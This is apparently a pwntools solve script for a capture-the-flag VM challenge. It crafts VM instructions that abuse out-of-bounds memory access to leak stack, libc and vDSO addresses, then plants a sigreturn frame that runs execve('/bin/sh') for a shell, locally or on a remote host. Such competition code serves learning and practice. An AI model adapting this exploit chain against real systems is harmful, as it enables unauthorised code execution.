from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chal"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    import shutil
    # a static binary keeps the path of its folder on the heap, in front of the VM. The offsets below
    # need a short path, such as /app on the contest server, so the local run uses a copy in /tmp
    shutil.copy(_path, "/tmp/navivm_chal")
    return process("/tmp/navivm_chal")

def p(_data, _arch = 64, endian = 'little'):
    switcher = {
        64: p64(_data & 0xffffffffffffffff, endian),
        32: p32(_data & 0xffffffff, endian),
        16: p16(_data & 0xffff, endian),
        8:  p8(_data & 0xff, endian)
    }
    return switcher[_arch]

chall = conn()

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

IMM = 0
REG = 1
MEM = 2

ADD = 0
SUB = 1
MUL = 2
MOV = 3

BRK = 4
OUT = 5

PROG_SIZE = 0x1000
USER_DISPATCH_SWITCH_SIZE = 0x1000
MESSAGE_SIZE = 0x2000

def operand(op_type, value):
    return p(op_type, 32) + p(value, 32)

def ins(op, a, b):
    return p(op, 32) + a + b

def add(a, b, optype1=IMM, optype2=IMM):
    return ins(ADD, operand(optype1, a), operand(optype2, b))

def sub(a, b, optype1=IMM, optype2=IMM):
    return ins(SUB, operand(optype1, a), operand(optype2, b))

def mul(a, b, optype1=IMM, optype2=IMM):
    return ins(MUL, operand(optype1, a), operand(optype2, b))

def mov(a, b, optype1=IMM, optype2=IMM):
    return ins(MOV, operand(optype1, a), operand(optype2, b))

def brk(amount):
    return ins(BRK, operand(IMM, amount), p(0))

def out():
    return ins(OUT, p(0), p(0))

def write_payload(offset, payload):
    ret = b''
    for i in range(0, abs(offset), 4):
        ret += mov(offset + i, int.from_bytes(payload[i : i + 4], 'little'), MEM, IMM)
    return ret

# distance from __kernel_vsyscall to __kernel_rt_sigreturn in the 32-bit vDSO. It depends on the kernel version:
# 0x30 on the contest server, 0x40 on Linux 7.4
VDSO_OFFSET = 0x30 if len(sys.argv) == 3 else 0x40

def main():
    payload = brk(0x100) + brk(0x200) + brk(8)
    payload += brk(-0x288) + brk(0x80) + brk(-0x100 + 2)
    state_addr_buf = -0xc
    stack_addr = -0xe14
    clear_key = -0xe78
    libc_addr = -0x458
    vsyscall = clear_key - 8
    inital = 0xcadd0
    int_0x80 = 0x000047c2
    rop_offset = -0x298
    payload += mov(0, stack_addr, REG, MEM)
    payload += add(0, 0x200, REG, IMM)
    payload += mov(1, libc_addr, REG, MEM)
    payload += sub(1, 0x3000, REG, IMM)
    payload += mov(2, vsyscall, REG, MEM)
    payload += add(2, VDSO_OFFSET, REG, IMM)
    payload += mov(state_addr_buf, 0, MEM, REG)
    pop_eax = 0x00067534
    bin_sh_str = 0x79af3
    rsp_off = -0x200 + 0xc
    datas = []
    frame = SigreturnFrame(kernel = 'i386')
    frame.eax = 0xb
    frame.ebx = bin_sh_str
    frame.ecx = 0
    frame.edx = 0
    frame.esp = 0
    frame.eip = 5
    frame.cs = 0x23
    frame.ss = 0x2b
    frame.ds = 0x2b
    frame.es = 0x2b
    payload += write_payload(rsp_off, bytes(frame))
    print(bytes(frame))
    # 0x2c = ebx
    # 0x44 = eip
    off = -0x200
    payload += add(off + 0x2c, 1, MEM, REG)
    payload += add(off + 0x44, 2, MEM, REG)
    payload += mov(rop_offset, 2, MEM, REG)
    sa(b'prog> ', payload)
    check()

if __name__ == "__main__":
    main()
